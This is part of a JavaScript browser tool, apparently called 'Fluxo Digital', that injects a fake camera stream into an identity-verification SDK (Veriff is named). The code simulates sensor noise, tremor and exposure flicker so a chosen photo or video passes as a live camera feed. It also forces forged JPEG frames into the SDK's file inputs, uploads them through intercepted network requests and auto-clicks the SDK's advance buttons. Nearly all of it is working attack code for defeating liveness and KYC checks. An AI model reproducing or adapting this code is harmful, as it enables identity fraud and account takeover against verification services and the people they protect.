    /* ── mídia ── */
    async function usarArquivo(arquivo) {
      if (!arquivo) return;
      try {
        await motor.usarFonte(arquivo);
        const f = motor.fonte;
        log('🖼 [2/5] foto no fluxo: sensor ' + motor.sensor.width + '×' + motor.sensor.height +
            ' → saída ' + CONFIG.largura + '×' + CONFIG.altura);
        q('[data-fd-info]').textContent =
          f.nome + ' · ' + f.largura + '×' + f.altura +
          (f.tipo === 'video' ? ' · em loop contínuo' : '') +
          ' · sensor ' + motor.sensor.width + '×' + motor.sensor.height;
        status('Mídia no ar. Enquadre no joystick e envie ao servidor.');
        aplicarZoom(1);
        js.centro();

        // Qualidade automática estilo câmera de celular (iPhone Pro Max / Galaxy J7):
        // encaixa a saída num perfil de celular assim que a imagem entra.
        if (CONFIG.qualidadeAutomatica && f.tipo === 'imagem') {
          const retrato = f.altura > f.largura;
          const alvo = retrato ? (CONFIG.perfilAutomatico || '1080x1920') : '1280x720';
          const par = String(alvo).split('x');
          aplicarResolucao(parseInt(par[0], 10), parseInt(par[1], 10));
        }

        // Envio automático: a foto selecionada já entra no fluxo do SDK.
        if (CONFIG.envioAutomatico) {
          log('🚀 foto selecionada → enviando ao fluxo automaticamente…');
          setTimeout(function () {
            enviar(true).catch(function (er) { log('❌ auto-envio: ' + ((er && er.message) || er)); });
          }, 180);
        }
      } catch (e) {
        status('Falha ao carregar a mídia: ' + e.message);
      }
    }

    q('[data-fd-arquivo]').addEventListener('change', (e) => {
      usarArquivo(e.target.files && e.target.files[0]);
    });

    const zona = q('[data-fd-zona]');
    zona.addEventListener('click', () => q('[data-fd-arquivo]').click());
    ['dragenter', 'dragover'].forEach((t) => zona.addEventListener(t, (e) => {
      e.preventDefault(); zona.classList.add('sobre');
    }));
    ['dragleave', 'drop'].forEach((t) => zona.addEventListener(t, (e) => {
      e.preventDefault(); zona.classList.remove('sobre');
    }));
    zona.addEventListener('drop', (e) => {
      const f = e.dataTransfer && e.dataTransfer.files && e.dataTransfer.files[0];
      if (f) usarArquivo(f);
    });
    doc.addEventListener('paste', (e) => {
      const itens = e.clipboardData && e.clipboardData.items;
      if (!itens) return;
      for (let i = 0; i < itens.length; i++) {
        if (itens[i].type && itens[i].type.indexOf('image') === 0) {
          const f = itens[i].getAsFile();
          if (f) { usarArquivo(f); e.preventDefault(); return; }
        }
      }
    });

    q('[data-fd-limpar]').addEventListener('click', () => {
      motor.montarFontePlaceholder();
      q('[data-fd-info]').textContent = 'nenhuma mídia escolhida';
      aplicarZoom(1); js.centro();
      status('Sensor de espera no ar.');
    });

    /* ── sliders ── */
    sliderZoom.addEventListener('input', (e) => aplicarZoom(parseFloat(e.target.value)));
    q('[data-fd-centralizar]').addEventListener('click', () => { js.centro(); aplicarZoom(1); });

    const grainSlider = q('[data-fd-grain]');
    const grainOut = q('[data-fd-grain-out]');
    grainSlider.addEventListener('input', (e) => {
      CONFIG.grain = parseInt(e.target.value, 10);
      grainOut.textContent = String(CONFIG.grain);
    });
    grainSlider.addEventListener('change', () => { motor.montarTiles(); });

    const tremorSlider = q('[data-fd-tremor]');
    const tremorOut = q('[data-fd-tremor-out]');
    tremorSlider.addEventListener('input', (e) => {
      const v = parseInt(e.target.value, 10);
      CONFIG.tremorMax = v;
      CONFIG.tremorMin = Math.min(PADRAO.tremorMin, v);
      motor.oscilador.maxAmplitude = v;
      motor.oscilador.minAmplitude = CONFIG.tremorMin;
      tremorOut.textContent = v + 'px';
    });

    const expSlider = q('[data-fd-exp]');
    const expOut = q('[data-fd-exp-out]');
    expSlider.addEventListener('input', (e) => {
      const milli = parseInt(e.target.value, 10) * 10;
      PADRAO.exposicaoMax = milli / 1000;
      PADRAO.exposicaoMin = Math.min(PADRAO.exposicaoMin, PADRAO.exposicaoMax);
      CONFIG.exposicaoMax = PADRAO.exposicaoMax;
      expOut.textContent = virgula(PADRAO.exposicaoMax);
    });

    const fpsSlider = q('[data-fd-fps]');
    const fpsOut = q('[data-fd-fps-out]');
    fpsSlider.addEventListener('change', (e) => {
      CONFIG.fps = parseInt(e.target.value, 10);
      fpsOut.textContent = String(CONFIG.fps);
      Stream.reconectar();
      Stream.anexar(q('[data-fd-preview]'));
      if (Injetor.ultimoAlvo) Stream.anexar(Injetor.ultimoAlvo);
      log('Fluxo Digital · stream reaberto a ' + CONFIG.fps + ' fps (srcObject direto, sem RTCPeerConnection).');
    });

    function aplicarResolucao(largura, altura) {
      CONFIG.largura = largura;
      CONFIG.altura = altura;
      motor.redimensionar(largura, altura);
      Stream.reconectar();
      Stream.anexar(q('[data-fd-preview]'));
      if (Injetor.ultimoAlvo) Stream.anexar(Injetor.ultimoAlvo);
      const sel = q('[data-fd-res]');
      if (sel) sel.value = largura + 'x' + altura;
      log('📱 saída ajustada para ' + largura + '×' + altura + '.');
    }

    q('[data-fd-res]').addEventListener('change', (e) => {
      const par = e.target.value.split('x');
      aplicarResolucao(parseInt(par[0], 10), parseInt(par[1], 10));
    });

    q('[data-fd-vinheta]').addEventListener('change', (e) => {
      CONFIG.vinheta = e.target.checked ? PADRAO.vinheta : 0;
      motor.vinheta = null;
    });
    q('[data-fd-auto]').addEventListener('change', (e) => {
      CONFIG.autoResgate = e.target.checked;
      Injetor.autoResgate = e.target.checked;
    });
    q('[data-fd-modo]').addEventListener('change', (e) => {
      CONFIG.redeModo = e.target.value;
      log('Fluxo Digital · rede em modo "' + CONFIG.redeModo + '".');
    });

    /* ── captura / envio ── */
    let ultimoBlob = null;
    const capturar = async () => { ultimoBlob = await motor.quadro(CONFIG.jpegQualidade); return ultimoBlob; };

    const nomeArquivo = () => {
      const d = new Date();
      const p = (n) => String(n).padStart(2, '0');
      return 'FD_' + d.getFullYear() + p(d.getMonth() + 1) + p(d.getDate()) + '_' +
             p(d.getHours()) + p(d.getMinutes()) + p(d.getSeconds()) + '.jpg';
    };

    function acionarGatilho() {
      const botoes = doc.querySelectorAll('button,[role=button],a');
      for (let i = 0; i < botoes.length; i++) {
        const b = botoes[i];
        if (b.closest('[data-fd-own]')) continue;
        if (b.disabled || b.getAttribute('aria-disabled') === 'true') continue;
        if (b.getAttribute('aria-hidden') === 'true') continue;
        const t = (b.textContent || '').trim().toLowerCase();
        if (!t || t.length > 28) continue;
        for (let j = 0; j < CONFIG.gatilhos.length; j++) {
          if (t.indexOf(CONFIG.gatilhos[j]) >= 0) {
            const r = b.getBoundingClientRect();
            if (r.width && r.height) { b.click(); return (b.textContent || '').trim(); }
          }
        }
      }
      return null;
    }

    /**
     * Escolhe o input[type=file] do SDK para receber o quadro.
     * Ordem de preferência: visível + habitável > habitável > qualquer um fora
     * do painel. Fica em cache por requisição porque o SDK recria o input a
     * cada passo do fluxo — chamar de novo a cada envio evita o input velho.
     */
    function escolherInputSDK() {
      let habitavel = null, qualquer = null;
      const candidatos = doc.querySelectorAll('input[type=file]');
      for (let i = 0; i < candidatos.length; i++) {
        const el = candidatos[i];
        if (el.closest && el.closest('[data-fd-own]')) continue;        /* é o nosso painel */
        if (el.hasAttribute('webkitdirectory')) continue;               /* aceita pasta, não quadro */
        const visivel = !!(el.offsetWidth || el.offsetHeight || el.getClientRects().length);
        if (!qualquer) qualquer = el;
        if (el.disabled || el.getAttribute('aria-disabled') === 'true') continue;
        if (visivel) return el;
        if (!habitavel) habitavel = el;
      }
      return habitavel || qualquer;
    }

    async function enviar(semAvancar) {
      status('Capturando o quadro do Fluxo Digital…');
      const blob = await capturar();
      const nome = nomeArquivo();
      log('🔍 [3/5] quadro validado: ' + nome + ' · ' + kilo(blob.size) + (blob && blob.size ? '' : ' · ATENÇÃO: vazio!'));
      let arquivo = blob;
      try { arquivo = new File([blob], nome, { type: 'image/jpeg', lastModified: Date.now() }); } catch (e) {}

      /* 1) injeta SÓ no input do SDK — nunca no input do nosso painel.
         O primeiro input[type=file] fora do painel pode ser um input morto do
         SDK (disabled, escondido, webkitdirectory, dentro de label sem
         listeners): injetar nele é atirar o arquivo no vazio e o Veriff fica
         esperando uma change que nunca chega. Escolhe-se o que está de fato
         visível e habitável; sem nenhum visível, cai no primeiro que aceita
         arquivo e não está desabilitado. */
      const input = escolherInputSDK();
      if (input) {
        try {
          const dt = new DataTransfer();
          dt.items.add(arquivo);
          input.files = dt.files;
          /* 'input' antes de 'change': parte dos SDKs (React controlado) só
             escuta o input; os dois eventos saem borbulhando para cobrir os
             dois estilos de listener. */
          input.dispatchEvent(new Event('input', { bubbles: true }));
          input.dispatchEvent(new Event('change', { bubbles: true }));
          status('Quadro injetado no input do SDK · ' + nome + ' · ' + kilo(blob.size));
          log('📤 [4/5] quadro injetado no input do SDK · ' + nome + ' · ' + kilo(blob.size));
        } catch (e) {
          status('Input do SDK indisponível; seguindo pela rede. (' + e.message + ')');
          log('⚠ [4/5] input do SDK indisponível — seguindo só pela rede. (' + e.message + ')');
        }
      } else {
        status('Nenhum input do SDK à vista; enviando só pela rede. (' + kilo(blob.size) + ')');
        log('⚠ [4/5] nenhum input do SDK à vista — enviando só pela rede. (' + kilo(blob.size) + ')');
      }

      /* 2) sobe pela rede interceptada */
      try {
        const resp = await fetch(CONFIG.endpointEnvio, { method: 'POST', body: arquivo });
        const dados = await resp.json();
        const d = (dados && dados.data) ? dados.data : dados;
        const resumo = d ? JSON.stringify(d).slice(0, 110) : 'ok';
        status('Servidor respondeu ' + resumo + ' · ' + kilo(blob.size));
        log('✅ [5/5] servidor respondeu: ' + resumo + ' · ' + kilo(blob.size));
      } catch (e) {
        status('Envio falhou: ' + e.message);
        log('❌ [5/5] envio falhou: ' + e.message);
      }

      /* 3) empurra o botão de avançar do SDK (desligue com FD.enviar(true)) */
      if (semAvancar !== true) {
        const botao = acionarGatilho();
        if (botao) log('Fluxo Digital · gatilho do SDK acionado: "' + botao + '".');
      }
      return blob;
    }

    q('[data-fd-enviar]').addEventListener('click', enviar);
    q('[data-fd-recapturar]').addEventListener('click', async () => {
      await capturar();
      status('Quadro recapturado · ' + kilo(ultimoBlob && ultimoBlob.size) + '.');
    });
    q('[data-fd-gatilho]').addEventListener('click', () => {
      const b = acionarGatilho();
      status(b ? 'Gatilho do SDK acionado: ' + b : 'Nenhum botão de avançar visível.');
    });
    q('[data-fd-reiniciar]').addEventListener('click', () => {
      Injetor.parar();
      Injetor.iniciar();
      Stream.reconectar();
      Stream.anexar(q('[data-fd-preview]'));
      if (Injetor.ultimoAlvo) Stream.anexar(Injetor.ultimoAlvo);
      log('Fluxo Digital · injeção reiniciada.');
    });

    q('[data-fd-colapsar]').addEventListener('click', (e) => {
      const colapsado = painel.raiz.classList.toggle('colapsado');
      e.target.textContent = colapsado ? '+' : '—';
      hudSuspenso = colapsado;
    });

    /* ── acordeão das seções + modo essencial (persistidos no storage) ── */
    const FD_CHAVE = 'fluxo-digital.painel.v2';
    const lerPrefs = () => { try { return JSON.parse(global.localStorage.getItem(FD_CHAVE) || '{}') || {}; } catch (e) { return {}; } };
    const gravarPrefs = (p) => { try { global.localStorage.setItem(FD_CHAVE, JSON.stringify(p)); } catch (e) {} };
    const prefs = lerPrefs();

    const secoes = painel.raiz.querySelectorAll('.fd-sec[data-fd-sec]');
    const aplicarPrefs = (p) => {
      if (p.essencial) painel.raiz.classList.add('essencial');
      if (Array.isArray(p.fechadas)) {
        secoes.forEach((sec) => {
          const nome = sec.getAttribute('data-fd-sec');
          sec.classList.toggle('fechada', p.fechadas.indexOf(nome) >= 0);
        });
      }
    };
    aplicarPrefs(prefs);
    secoes.forEach((sec) => {
      const h = sec.querySelector('h4');
      if (!h) return;
      h.addEventListener('click', () => {
        sec.classList.toggle('fechada');
        const p = lerPrefs();
        p.fechadas = [];
        secoes.forEach((s) => { if (s.classList.contains('fechada')) p.fechadas.push(s.getAttribute('data-fd-sec')); });
        gravarPrefs(p);
      });
    });

    const btnEssencial = q('[data-fd-essencial]');
    const rotuloEssencial = (on) => { if (btnEssencial) btnEssencial.textContent = on ? '▣' : '⌁'; };
    rotuloEssencial(!!prefs.essencial);
    if (btnEssencial) {
      btnEssencial.addEventListener('click', () => {
        const on = painel.raiz.classList.toggle('essencial');
        const p = lerPrefs(); p.essencial = on; gravarPrefs(p);
        rotuloEssencial(on);
      });
    }

    /* arrastar pelo cabeçalho */
    (function () {
      const cab = q('[data-fd-head]');
      let arrastando = false, dx = 0, dy = 0;
      cab.addEventListener('pointerdown', (e) => {
        if (e.target.tagName === 'BUTTON') return;
        arrastando = true;
        const r = painel.raiz.getBoundingClientRect();
        dx = e.clientX - r.left; dy = e.clientY - r.top;
        cab.style.cursor = 'grabbing';
        try { cab.setPointerCapture(e.pointerId); } catch (er) {}
      });
      cab.addEventListener('pointermove', (e) => {
        if (!arrastando) return;
        painel.raiz.style.left = (e.clientX - dx) + 'px';
        painel.raiz.style.top = (e.clientY - dy) + 'px';
        painel.raiz.style.right = 'auto';
      });
      const fim = () => { arrastando = false; cab.style.cursor = 'grab'; };
      cab.addEventListener('pointerup', fim);
      cab.addEventListener('pointercancel', fim);
    })();

    /* atalhos globais */
    doc.addEventListener('keydown', (e) => {
      const tag = (e.target && e.target.tagName) || '';
      if (/^(INPUT|TEXTAREA|SELECT)$/.test(tag)) return;
      const passo = e.shiftKey ? 0.18 : 0.06;
      if (e.key === 'ArrowLeft') { js.definir(motor.panX - passo, motor.panY); e.preventDefault(); }
      else if (e.key === 'ArrowRight') { js.definir(motor.panX + passo, motor.panY); e.preventDefault(); }
      else if (e.key === 'ArrowUp') { js.definir(motor.panX, motor.panY - passo); e.preventDefault(); }
      else if (e.key === 'ArrowDown') { js.definir(motor.panX, motor.panY + passo); e.preventDefault(); }
      else if (e.key === '+' || e.key === '=') { aplicarZoom(motor.zoom + 0.1); e.preventDefault(); }
      else if (e.key === '-' || e.key === '_') { aplicarZoom(motor.zoom - 0.1); e.preventDefault(); }
      else if (e.key === '0') { js.centro(); aplicarZoom(1); }
      else if (e.key === 'Enter' && (e.metaKey || e.ctrlKey)) { enviar(); e.preventDefault(); }
    });

    /* o pré-visualizador recebe o MESMO stream do SDK */
    Stream.anexar(q('[data-fd-preview]'));

    Injetor.iniciar();
    Injetor.observer = Injetor.observadorPrincipal;

    /* ── laço de render + bomba de reserva com a aba oculta ── */
    let bomba = null;
    function laco() {
      try { motor.desenhar(); } catch (e) { /* um quadro falho não pode matar o stream */ }
      pedido = global.requestAnimationFrame ? requestAnimationFrame(laco) : setTimeout(laco, 1000 / CONFIG.fps);
    }
    let pedido = requestAnimationFrame(laco);

    doc.addEventListener('visibilitychange', () => {
      hudSuspenso = doc.hidden || painel.raiz.classList.contains('colapsado');
      if (doc.hidden && !bomba) {
        /* rAF morre em segundo plano: sem isto o stream congela e o SDK
           lê o mesmo quadro uma vez após a outra */
        bomba = setInterval(() => { motor.desenhar(); }, Math.max(33, 1000 / Math.min(CONFIG.fps, 15)));
      } else if (!doc.hidden && bomba) {
        clearInterval(bomba); bomba = null;
        motor.ultimoT = agoraMs();
      }
    });

    /* ── API pública ── */
    const FD = (global.FluxoDigital = global.FluxoDigital || {});
    FD.version = FD_VERSION;
    FD.config = CONFIG;
    FD.padrao = PADRAO;
    FD.motor = motor;
    FD._motor = motor;
    FD.stream = Stream.stream;
    FD.trilha = Stream.trilha;
    try { Object.defineProperty(FD, 'stream', { get: function () { return Stream.stream; }, configurable: true }); } catch (e) {}
    try { Object.defineProperty(FD, 'trilha', { get: function () { return Stream.trilha; }, configurable: true }); } catch (e) {}
    FD.regras = REGRAS;
    FD.rede = Rede;
    FD.injetor = Injetor;
    FD.joystick = js;
    FD.painel = painel.raiz;
    FD.media = (m) => usarArquivo(m && m.length ? m[0] : m);
    FD.enviar = enviar;
    FD.capturar = capturar;
    FD.zoom = aplicarZoom;
    FD.enquadrar = (x, y, z) => { js.definir(x, y); if (z != null) aplicarZoom(z); };
    FD.ultimoQuadro = () => ultimoBlob;
    FD._log = (linha) => {
      try { if (global.console && global.console.log) global.console.log('[Fluxo Digital 🔥]', linha); } catch (e) {}
      const d = new Date();
      const h = String(d.getHours()).padStart(2, '0') + ':' + String(d.getMinutes()).padStart(2, '0') +
                ':' + String(d.getSeconds()).padStart(2, '0');
      filaLog.push(h + '  ' + linha);
      if (!logAgendado) { logAgendado = true; requestAnimationFrame(flushLog); }
    };
    FD.estado = () => ({
      fps: Math.round(motor.fps),
      quadros: motor.frame,
      delta: motor.delta,
      sigma: motor.sigma,
      tremorPx: motor.oscilador.amplitude,
      alphaExposicao: motor.oscilador.alpha,
      grao: CONFIG.grain,
      midia: motor.fonte ? {
        tipo: motor.fonte.tipo, nome: motor.fonte.nome,
        largura: motor.fonte.largura, altura: motor.fonte.altura
      } : null,
      sensor: motor.sensor.width + '×' + motor.sensor.height,
      stream: Stream.stream ? Stream.stream.id : null,
      trilha: Stream.trilha ? Stream.trilha.readyState : null,
      rtcPeerConnection: false,
      alvoSDK: Injetor.ultimoAlvo
        ? (Injetor.ultimoAlvo.id || Injetor.ultimoAlvo.getAttribute('data-testid') || 'video') : null,
      interceptados: Rede.interceptados,
      passagens: Rede.passagens,
      zoom: motor.zoom,
      pan: [motor.panX, motor.panY]
    });

    FD._log('Fluxo Digital v' + FD.version + ' no ar · captureStream(' + CONFIG.fps +
            ') atribuído direto ao srcObject · 0 RTCPeerConnection.');
    aplicarZoom(1);
    hud();
    return FD;
  }

  if (typeof document !== 'undefined') {
    const iniciar = function () {
      try { boot(); }
      catch (e) {
        try { if (global.console && console.error) console.error('[Fluxo Digital 🔥] boot falhou:', e); } catch (e2) {}
      }
    };
    if (document.readyState === 'loading') {
      document.addEventListener('DOMContentLoaded', iniciar, { once: true });
    } else {
      setTimeout(iniciar, 0);
    }
  }

  /* exports para teste fora do navegador */
  if (typeof module !== 'undefined' && module.exports) {
    module.exports = {
      PADRAO, CONFIG, clamp, lerp, criarRng, gerarCampoRuido, criarTileRuido,
      OsciladorVivo, MotorCMOS, REGRAS, Rede, Stream, Injetor, criarResposta
    };
  }
})(typeof globalThis !== 'undefined' ? globalThis : this);
